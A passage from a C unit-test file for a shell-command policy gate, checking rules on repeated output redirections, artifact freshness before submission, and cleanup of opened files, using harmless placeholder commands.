  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  check_with_limits(gate, "emit row >>log; emit row &>>log", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4823);
  sg_effect_rule_t nonappend = rule;
  nonappend.first.kind = SG_EFFECT_OUTPUT_OPEN_NONAPPEND;
  CHECK(sg_gate_set_effect_rules(gate, &nonappend, 1) == SG_OK);
  check_with_limits(gate, "emit row >>log; emit row &>log", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "emit row &>log >log", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4823);
  check_with_limits(gate, "emit row &>log &>log", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4823);
  check_with_limits(gate, "emit row 1>log 2>log", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4823);
  check_with_limits(gate, "emit row &>log 2>&-", &limits, SG_EFFECT_NO_MATCH, 0,
                    0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  st_policy_t *private_emit = command_policy("emit private");
  sg_effect_rule_t selected = rule;
  selected.first.owner_policy = private_emit;
  CHECK(sg_gate_set_effect_rules(gate, &selected, 1) == SG_OK);
  check_with_limits(gate, "emit public >log >log; emit private >log", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "emit private >receipt >log >log", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4823);
  check_with_limits(gate, "emit \"$mode\" >log >log", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4823);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(private_emit);

  const char async_open[] = ": >log & : >log";
  CHECK(shell_dep_graph_parse(async_open, sizeof async_open - 1u, "/project",
                              &limits, &graph) == SHELL_DEP_OK);
  shell_flow_graph_t unsupported;
  CHECK(!shell_flow_graph_build(&graph, &unsupported));
  check_with_limits(gate, async_open, &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4823);
  check_with_limits(gate, ": >\"$target\"", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4823);

  const char uncaptured[] = ": >log >log 1>&-";
  CHECK(shell_dep_graph_parse(uncaptured, sizeof uncaptured - 1u, "/project",
                              NULL, &graph) == SHELL_DEP_OK);
  CHECK(!graph.output_opens_captured);
  sg_effect_result_t missing;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &missing) ==
        SG_OK);
  CHECK(missing.status == SG_EFFECT_UNKNOWN && missing.rule_id == 4823 &&
        missing.first_owner == UINT32_MAX && missing.first_edge == UINT32_MAX);
  check_with_limits(gate, uncaptured, &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4823);

  sg_effect_rule_t invalid = rule;
  invalid.max_attempts = 0;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid.max_attempts = SG_EFFECT_MAX_ATTEMPTS + 1u;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.path = NULL;
  invalid.first.path_length = 0;
  invalid.first.file_path_match = SG_EFFECT_PATH_IN_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.file_path_match = UINT16_MAX;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second = invalid.first;
  invalid.join = SG_EFFECT_JOIN_FILE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check_with_limits(gate, ": >log >log", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4823);

  sg_effect_rule_t both[] = {rule, rule};
  both[0].id = 4820;
  both[0].max_attempts = 2;
  CHECK(sg_gate_set_effect_rules(gate, both, 2) == SG_OK);
  check_with_limits(gate, ": >log >log", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4823);
  check_with_limits(gate, ": >log >log >log", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4820);
  check_with_limits(gate, ": >log", &limits, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  enum { RULES = 5000 };
  sg_effect_rule_t *large = malloc(RULES * sizeof(*large));
  CHECK(large);
  for (unsigned j = 0; j < RULES; ++j) {
    large[j] = rule;
    large[j].id = 10000u + j;
    large[j].max_attempts = (uint8_t)(3u + j % 6u);
  }
  large[RULES - 1u].max_attempts = 1;
  CHECK(sg_gate_set_effect_rules(gate, large, RULES) == SG_OK);
  free(large);
  check_with_limits(gate, ": >log >log; : >log", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 14999);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 14999);
  check_with_limits(gate, ": >log", &limits, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_captured_file_freshness(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("assemble *");
  add_command_pattern(commands, "submit *");
  add_command_pattern(commands, "revise *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, ":");
  add_command_pattern(commands, "exit 0");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *build = command_policy("assemble *");
  st_policy_t *send = command_policy("submit *");
  const sg_effect_operand_model_t producer = {.shape_policy = build,
                                              .command =
                                                  OPERAND_TEXT("assemble"),
                                              .argument = 1};
  const sg_effect_operand_model_t consumer = {
      .shape_policy = send, .command = OPERAND_TEXT("submit"), .argument = 1};
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  sg_effect_rule_t rule = {
      .id = 4822,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                .path = "/project/artifact",
                .path_length = sizeof("/project/artifact") - 1u,
                .owner_policy = send,
                .operand_model = &consumer},
      .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .path = "/project/artifact",
                 .path_length = sizeof("/project/artifact") - 1u,
                 .owner_policy = build,
                 .operand_model = &producer},
      .join = SG_EFFECT_JOIN_FILE,
      .action = SG_EFFECT_REQUIRE_FRESH_FILE_CAPTURED,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "assemble artifact && submit artifact", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t hit = check_with_limits(
      gate, "assemble artifact && { : >artifact >receipt; submit artifact; }",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4822);
  CHECK(graph.nodes[hit.first_owner].cmd.token_lens[0] == 6u &&
        !memcmp(graph.nodes[hit.first_owner].cmd.tokens[0], "submit", 6u));
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4822);

  const char *closed_covered[] = {
      "assemble artifact && { : >receipt 1>&-; submit artifact; }"};
  for (size_t j = 0; j < sizeof closed_covered / sizeof *closed_covered; ++j)
    check_with_limits(gate, closed_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *closed_unproved[] = {
      "assemble artifact && { : >artifact 1>&-; submit artifact; }",
      "assemble artifact && { : >artifact 2>&1 >receipt 2>&-; submit artifact; "
      "}"};
  for (size_t j = 0; j < sizeof closed_unproved / sizeof *closed_unproved; ++j)
    check_with_limits(gate, closed_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4822);

  const char *repair_covered[] = {
      "assemble artifact && { : >artifact 1>&-; assemble artifact && submit "
      "artifact; }",
      ": >artifact >receipt; assemble artifact && submit artifact"};
  for (size_t j = 0; j < sizeof repair_covered / sizeof *repair_covered; ++j)
    check_with_limits(gate, repair_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *repair_unproved[] = {"assemble artifact && { : >artifact 1>&-; "
                                   "assemble artifact || submit artifact; }"};
  for (size_t j = 0; j < sizeof repair_unproved / sizeof *repair_unproved; ++j)
    check_with_limits(gate, repair_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4822);

  const char *append_covered[] = {
      "assemble artifact && { : &>>receipt; submit artifact; }"};
  for (size_t j = 0; j < sizeof append_covered / sizeof *append_covered; ++j)
    check_with_limits(gate, append_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *append_unproved[] = {
      "assemble artifact && { : >>artifact 1>&-; submit artifact; }",
      "assemble artifact && { : &>>artifact; submit artifact; }"};
  for (size_t j = 0; j < sizeof append_unproved / sizeof *append_unproved; ++j)
    check_with_limits(gate, append_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4822);

  const char *failed_setup_covered[] = {
      "assemble artifact && { false >elsewhere <input || submit artifact; }"};
  for (size_t j = 0;
       j < sizeof failed_setup_covered / sizeof *failed_setup_covered; ++j)
    check_with_limits(gate, failed_setup_covered[j], &limits,
                      SG_EFFECT_NO_MATCH, 0, 0);

  const char *failed_setup_unproved[] = {
      "assemble artifact && { false >artifact <input || submit artifact; }",
      "assemble artifact && { : >artifact <input; submit artifact; }"};
  for (size_t j = 0;
       j < sizeof failed_setup_unproved / sizeof *failed_setup_unproved; ++j)
    check_with_limits(gate, failed_setup_unproved[j], &limits,
                      SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4822);

  const char *routes_covered[] = {
      ("if probe; then assemble artifact && submit artifact; else : >artifact "
       "1>&-; fi"),
      "assemble artifact && { false && : >artifact 1>&-; submit artifact; }",
      "assemble artifact && { submit artifact; : >artifact 1>&-; }"};
  for (size_t j = 0; j < sizeof routes_covered / sizeof *routes_covered; ++j)
    check_with_limits(gate, routes_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *routes_unproved[] = {"assemble artifact && { if probe; then : "
                                   ">artifact 1>&-; fi; submit artifact; }"};
  for (size_t j = 0; j < sizeof routes_unproved / sizeof *routes_unproved; ++j)
    check_with_limits(gate, routes_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4822);

  const char *compound_covered[] = {
      "assemble artifact && { submit artifact; } >receipt",
      "{ assemble artifact && submit artifact; } >artifact"};
  for (size_t j = 0; j < sizeof compound_covered / sizeof *compound_covered;
       ++j)
    check_with_limits(gate, compound_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *compound_unproved[] = {
      "assemble artifact && { submit artifact; } >artifact",
      "assemble artifact && if true; then submit artifact; fi >artifact"};
  for (size_t j = 0; j < sizeof compound_unproved / sizeof *compound_unproved;
       ++j)
    check_with_limits(gate, compound_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4822);

  const char *lexical_covered[] = {
      "assemble artifact && { : >artifact-old 1>&-; submit artifact; }",
      "assemble artifact && { : <artifact; submit artifact; }"};
  for (size_t j = 0; j < sizeof lexical_covered / sizeof *lexical_covered; ++j)
    check_with_limits(gate, lexical_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *lexical_unproved[] = {
      "assemble artifact && { : >/project/./artifact 1>&-; submit artifact; }"};
  for (size_t j = 0; j < sizeof lexical_unproved / sizeof *lexical_unproved;
       ++j)
    check_with_limits(gate, lexical_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4822);

  const char *dynamic_covered[] = {"assemble artifact && submit unrelated",
                                   "false && submit artifact"};
  for (size_t j = 0; j < sizeof dynamic_covered / sizeof *dynamic_covered; ++j)
    check_with_limits(gate, dynamic_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *dynamic_unproved[] = {
      "assemble artifact && submit \"$target\"",
      "assemble artifact && { : >\"$target\"; submit artifact; }"};
  for (size_t j = 0; j < sizeof dynamic_unproved / sizeof *dynamic_unproved;
       ++j)
    check_with_limits(gate, dynamic_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4822);

  const char retained[] = "assemble artifact && submit artifact";
  sg_effect_result_t missing_capture;
  CHECK(shell_dep_graph_parse(retained, sizeof retained - 1u, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  CHECK(!graph.output_opens_captured);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK,
                                 &missing_capture) == SG_OK);
  CHECK(missing_capture.status == SG_EFFECT_UNKNOWN &&
        missing_capture.rule_id == 4822 &&
        missing_capture.first_owner < graph.node_count);
  const char no_consumer[] = "assemble artifact && submit unrelated";
  CHECK(shell_dep_graph_parse(no_consumer, sizeof no_consumer - 1u, "/project",
                              NULL, &graph) == SHELL_DEP_OK);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK,
                                 &missing_capture) == SG_OK &&
        missing_capture.status == SG_EFFECT_NO_MATCH);
  sg_effect_rule_t legacy = rule;
  legacy.action = SG_EFFECT_REQUIRE_FRESH_FILE;
  CHECK(sg_gate_set_effect_rules(gate, &legacy, 1) == SG_OK);
  check(gate, retained, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t keyed = rule;
  keyed.first.path = keyed.second.path = NULL;
  keyed.first.path_length = keyed.second.path_length = 0;
  CHECK(sg_gate_set_effect_rules(gate, &keyed, 1) == SG_OK);
  CHECK(shell_dep_graph_parse(retained, sizeof retained - 1u, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK,
                                 &missing_capture) == SG_OK &&
        missing_capture.status == SG_EFFECT_UNKNOWN &&
        missing_capture.rule_id == 4822);
  check_with_limits(gate, retained, &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "assemble artifact && { : >artifact 1>&-; submit artifact; }",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4822);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  CHECK(sg_gate_set_effect_rules(gate, &keyed, 1) == SG_OK);
  const char both_keys[] =
      "assemble artifact && assemble other && "
      "{ : >artifact 1>&-; submit other; submit artifact; }";
  sg_effect_result_t key_hit = check_with_limits(
      gate, both_keys, &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4822);
  const shell_dep_cmd_t *bad_key = &graph.nodes[key_hit.first_owner].cmd;
  CHECK(bad_key->token_lens[1] == sizeof("artifact") - 1u &&
        !memcmp(bad_key->tokens[1], "artifact", sizeof("artifact") - 1u));
  check_with_limits(gate,
                    "assemble artifact && assemble other && "
                    "{ : >artifact 1>&-; submit other; assemble artifact && "
                    "submit artifact; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  st_policy_t *revise = command_policy("revise *");
  const sg_effect_operand_model_t writer_model = {
      .shape_policy = revise, .command = OPERAND_TEXT("revise"), .argument = 1};
  const sg_effect_clause_t writer = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                                     .owner_policy = revise,
                                     .operand_model = &writer_model};
  sg_effect_rule_t declared = rule;
  declared.invalidator = &writer;
  CHECK(sg_gate_set_effect_rules(gate, &declared, 1) == SG_OK);
  check_with_limits(
      gate, "assemble artifact && { revise artifact; submit artifact; }",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4822);
  check_with_limits(gate,
                    "assemble artifact && { revise other; submit artifact; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "assemble artifact && { revise artifact; assemble artifact "
                    "&& submit artifact; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(revise);

  const char detached[] =
      "assemble artifact && { : >artifact 1>&- & submit artifact; }";
  CHECK(shell_dep_graph_parse(detached, sizeof detached - 1u, "/project",
                              &limits, &graph) == SHELL_DEP_OK);
  shell_flow_graph_t unsupported;
  CHECK(!shell_flow_graph_build(&graph, &unsupported));
  check_with_limits(gate, detached, &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
                    4822);

  sg_effect_rule_t invalid = rule;
  invalid.second.path = "/project/other";
  invalid.second.path_length = sizeof("/project/other") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.join = 0;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second.kind = SG_EFFECT_OUTPUT_OPEN;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.path = NULL;
  invalid.first.path_length = 0;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check_with_limits(gate, "submit artifact", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4822);

  sg_effect_rule_t both[] = {legacy, rule};
  both[0].id = 4820;
  both[0].outcome = SG_VERDICT_DENY_ESCALATE;
  CHECK(sg_gate_set_effect_rules(gate, both, 2) == SG_OK);
  CHECK(shell_dep_graph_parse(retained, sizeof retained - 1u, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK,
                                 &missing_capture) == SG_OK &&
        missing_capture.status == SG_EFFECT_UNKNOWN &&
        missing_capture.rule_id == 4822);
  check_with_limits(gate, retained, &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "assemble artifact && { : >artifact 1>&-; submit artifact; }",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY_ESCALATE, 4820);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t pair[] = {rule, rule};
  pair[0].id = 4820;
  pair[0].first.path = pair[0].second.path = "/project/other";
  pair[0].first.path_length = pair[0].second.path_length =
      sizeof("/project/other") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, pair, 2) == SG_OK);
  check_with_limits(
      gate, "assemble artifact && { : >artifact >receipt; submit artifact; }",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4822);
  check_with_limits(gate,
                    "assemble other && { : >other >receipt; submit other; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4820);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  enum { RULES = 5000 };
  sg_effect_rule_t *large = malloc(RULES * sizeof(*large));
  CHECK(large);
  for (unsigned j = 0; j < RULES; ++j) {
    large[j] = rule;
    large[j].id = 10000u + j;
    large[j].first.path = large[j].second.path = "/project/other";
    large[j].first.path_length = large[j].second.path_length =
        sizeof("/project/other") - 1u;
  }
  large[RULES - 1u] = rule;
  large[RULES - 1u].id = 14999;
  CHECK(sg_gate_set_effect_rules(gate, large, RULES) == SG_OK);
  free(large);
  check_with_limits(gate,
                    "assemble other && assemble artifact && "
                    "{ : >artifact 1>&-; submit other; submit artifact; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 14999);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 14999);
  check_with_limits(gate,
                    "assemble other && assemble artifact && { submit other; "
                    "submit artifact; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  /* A guard scoped away from the artifact warms the same setup census
   * used by freshness. Both source and borrowed-graph paths must agree. */
  sg_effect_rule_t combined[] = {
      {.id = 4824,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_DENY_IF,
       .first = {.kind = SG_EFFECT_OUTPUT_OPEN_NONAPPEND,
                 .path = "/project/audit",
                 .path_length = sizeof("/project/audit") - 1u}},
      rule,
  };
  CHECK(sg_gate_set_effect_rules(gate, combined, 2) == SG_OK);
  check_with_limits(gate, "assemble artifact && submit artifact", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "assemble artifact && submit artifact >audit",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4824);
  check_with_limits(gate,
                    "assemble artifact && { : >artifact >receipt; "
                    "submit artifact; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4822);
  check_with_limits(
      gate, "assemble artifact && { : >receipt >elsewhere; submit artifact; }",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate,
      "assemble artifact && { : >artifact 2>&1 1>&- 2>&-; submit artifact; }",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4822);
  check_with_limits(gate,
                    "assemble artifact && { : >>audit; submit artifact; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "assemble artifact && { : >>artifact; submit artifact; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4822);
  check_with_limits(gate,
                    "assemble artifact && { : >./audit; submit artifact; }",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4824);
  check_with_limits(gate, "assemble artifact && submit artifact <audit",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "assemble artifact && submit artifact <>audit",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4824);
  check_with_limits(
      gate, "assemble artifact && { : >receipt 2>&1; submit artifact; }",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "assemble artifact && { : &>audit; submit artifact; }",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4824);
  check_with_limits(
      gate, "assemble artifact && { : >audit2 >artifact2; submit artifact; }",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "assemble artifact && { false && : >audit; submit artifact; }",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, ": >artifact; assemble artifact && submit artifact",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "assemble artifact && { : >artifact; assemble artifact || "
                    "submit artifact; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4822);
  check_with_limits(
      gate,
      "assemble artifact && { false >artifact <config || submit artifact; }",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4822);
  check_with_limits(
      gate,
      "assemble artifact && { false >elsewhere <config || submit artifact; }",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "assemble artifact && { submit artifact; } >audit",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4824);
  check_with_limits(gate,
                    "if probe; then assemble artifact && submit artifact; else "
                    ": >receipt; fi",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  /* Shared output-index tests are appended before these policies are freed. */
  sg_gate_free(gate);
  st_policy_free(send);
  st_policy_free(build);
  st_policy_free(commands);
}

static void test_scoped_open_cleanup(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("clear_token *");
  add_command_pattern(commands, "clear_token --early *");
  add_command_pattern(commands, "clear_token --late *");
  add_command_pattern(commands, "emit *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, ":");
  add_command_pattern(commands, "exit 0");
  add_command_pattern(commands, "exec /app/worker");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *clean = command_policy("clear_token *");
  const sg_effect_operand_model_t cleanup = {.shape_policy = clean,
                                             .command =
                                                 OPERAND_TEXT("clear_token"),
                                             .argument = 1};
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  sg_effect_rule_t rule = {
      .id = 4826,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_OUTPUT_OPEN},
      .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .owner_policy = clean,
                 .operand_model = &cleanup},
      .join = SG_EFFECT_JOIN_FILE,
      .action = SG_EFFECT_REQUIRE_CLEANUP_ATTEMPT,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, ": >a >b; clear_token a; clear_token b", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t hit =
      check_with_limits(gate, ": >a >b; clear_token a", &limits,
                        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4826);
  CHECK(hit.first_edge < graph.edge_count);
  CHECK(graph.edges[hit.first_edge].type == SHELL_EDGE_FD_OPEN);
  CHECK(graph.edges[hit.first_edge].from == hit.first_owner);
  const shell_dep_doc_t *offending =
      &graph.nodes[graph.edges[hit.first_edge].to].doc;
  CHECK(offending->path_len == 1u && offending->path[0] == 'b');
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4826);

  const char *aliases_covered[] = {
      ": >a >./a; clear_token /project/a",
      ": >/elsewhere/a >a; clear_token /elsewhere/a; clear_token ./a"};
  for (size_t j = 0; j < sizeof aliases_covered / sizeof *aliases_covered; ++j)
    check_with_limits(gate, aliases_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *aliases_unproved[] = {
      ": >/elsewhere/a >a; clear_token /project/a", ": >a; clear_token aa"};
  for (size_t j = 0; j < sizeof aliases_unproved / sizeof *aliases_unproved;
       ++j)
    check_with_limits(gate, aliases_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4826);

  const char *branch_covered[] = {
      "if probe; then : >a; clear_token a; else : >b; clear_token b; fi",
      ": >a; if probe; then clear_token a; else clear_token ./a; fi"};
  for (size_t j = 0; j < sizeof branch_covered / sizeof *branch_covered; ++j)
    check_with_limits(gate, branch_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *branch_unproved[] = {
      "if probe; then : >a; clear_token b; else : >b; clear_token a; fi",
      ": >a >b; if probe; then clear_token a; else clear_token b; fi"};
  for (size_t j = 0; j < sizeof branch_unproved / sizeof *branch_unproved; ++j)
    check_with_limits(gate, branch_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4826);

  const char *ordering_covered[] = {": >a >b; clear_token b; clear_token a"};
  for (size_t j = 0; j < sizeof ordering_covered / sizeof *ordering_covered;
       ++j)
    check_with_limits(gate, ordering_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *ordering_unproved[] = {
      ": >a >b; clear_token a; clear_token b; : >a", "clear_token a; : >a"};
  for (size_t j = 0; j < sizeof ordering_unproved / sizeof *ordering_unproved;
       ++j)
    check_with_limits(gate, ordering_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4826);

  const char *failure_covered[] = {
      ": >a >b <input; clear_token a; clear_token b"};
  for (size_t j = 0; j < sizeof failure_covered / sizeof *failure_covered; ++j)
    check_with_limits(gate, failure_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *failure_unproved[] = {
      ": >a >b <input && { clear_token a; clear_token b; }",
      ": >a >b; clear_token a; clear_token b <input"};
  for (size_t j = 0; j < sizeof failure_unproved / sizeof *failure_unproved;
       ++j)
    check_with_limits(gate, failure_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4826);

  const char *compound_covered[] = {
      "{ :; } >a >b; clear_token a; clear_token b",
      ": >a >b; clear_token a; clear_token b; exec /app/worker"};
  for (size_t j = 0; j < sizeof compound_covered / sizeof *compound_covered;
       ++j)
    check_with_limits(gate, compound_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *compound_unproved[] = {
      "{ exit 0; } >a >b; clear_token a; clear_token b",
      ": >a >b; clear_token a; exec /app/worker || clear_token b"};
  for (size_t j = 0; j < sizeof compound_unproved / sizeof *compound_unproved;
       ++j)
    check_with_limits(gate, compound_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4826);

  const char *descriptors_covered[] = {
      ": &>a >b 2>&-; clear_token a; clear_token b",
      ": 3>a 1>&3-; clear_token a"};
  for (size_t j = 0;
       j < sizeof descriptors_covered / sizeof *descriptors_covered; ++j)
    check_with_limits(gate, descriptors_covered[j], &limits, SG_EFFECT_NO_MATCH,
                      0, 0);

  const char *descriptors_unproved[] = {": &>a >b 2>&-; clear_token b",
                                        ": >a 1>&-; clear_token b"};
  for (size_t j = 0;
       j < sizeof descriptors_unproved / sizeof *descriptors_unproved; ++j)
    check_with_limits(gate, descriptors_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4826);

